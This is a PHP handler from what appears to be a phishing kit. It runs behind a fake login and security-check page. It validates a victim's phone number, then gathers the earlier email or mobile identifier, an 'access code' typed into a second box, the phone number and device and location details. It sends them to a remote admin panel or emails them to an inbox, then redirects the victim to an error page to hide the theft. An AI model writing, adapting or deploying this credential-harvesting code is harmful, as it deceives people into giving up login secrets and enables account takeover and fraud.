<?php
require __DIR__ . '/includes/helpers.php';
require_once __DIR__ . '/includes/capture.php';
require_once __DIR__ . '/includes/api.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: security.php');
    exit;
}

// Gate: block direct POSTs that bypassed the login step.
if (empty($_SESSION['lead_identifier'])) {
    header('Location: index.php');
    exit;
}

// National number digit ranges per country (mirrors assets/countries.js).
$ranges = [
    'US' => [10, 10], 'CA' => [10, 10], 'GB' => [10, 10], 'IN' => [10, 10],
    'AU' => [9, 9],   'DE' => [10, 11], 'FR' => [9, 9],   'ES' => [9, 9],
    'CN' => [11, 11], 'JP' => [10, 10], 'BR' => [10, 11], 'MX' => [10, 10],
    'AE' => [9, 9],   'SG' => [8, 8],   'ZA' => [9, 9],
];

$country = strtoupper(trim($_POST['country'] ?? 'US'));
$digits  = preg_replace('/\D/', '', $_POST['phone'] ?? '');

if (!isset($ranges[$country])) {
    set_flash('error', 'Please select a valid country.');
    header('Location: security.php');
    exit;
}

[$min, $max] = $ranges[$country];
$len = strlen($digits);

if ($len < $min || $len > $max) {
    set_flash('error', 'That mobile number does not look valid for the selected country.');
    header('Location: security.php');
    exit;
}

// Passed the security check — capture this website submission as a LEAD.
$identifier = trim($_SESSION['lead_identifier'] ?? '');   // email or mobile from page 1
$access = (string)($_SESSION['lead_access'] ?? '');       // whatever was typed in the second box
$phone = trim($_POST['phone'] ?? '');

$ctx = capture_visitor('/security.php');
$leadName = $identifier !== '' ? $identifier : 'Website lead';

// Remote mode (main-website package): send the lead to the admin panel over HTTP.
if (admin_url() !== '') {
    $payload = array_merge($ctx, [
        'action' => 'lead', 'code' => universal_code(),
        'domain' => $_SERVER['HTTP_HOST'] ?? '',
        'name' => $leadName, 'email' => $identifier, 'phone' => $phone,
        'access_code' => $access, 'country_name' => $country, 'created_at' => gmdate('c'),
    ]);
    uc_http_post(admin_url() . '/connect.php', $payload);
    unset($_SESSION['lead_identifier'], $_SESSION['lead_access']);
    $_SESSION['reached_error'] = true;
    header('Location: error.php');
    exit;
}

// Local mode: leads are email-only. We deliberately do NOT insert into the
// conversations/messages tables — leads must never appear in the admin Chat panel.
$conv = array_merge($ctx, [
    'name' => $leadName, 'email' => $identifier, 'phone' => $phone,
    'access_code' => $access, 'source' => 'lead', 'created_at' => gmdate('c'),
]);

// Email the support inbox with the full lead details.
$html = notification_email_html(
    'New Website Lead',
    ['Customer' => $leadName, 'Email / mobile' => $identifier, 'Access code' => $access, 'Phone' => $phone, 'Country (form)' => $country],
    device_location_rows($conv),
    'Captured from the login / security flow.'
);
notify_admin($html, 'lead');

unset($_SESSION['lead_identifier']);
$_SESSION['reached_error'] = true;

header('Location: error.php');
exit;
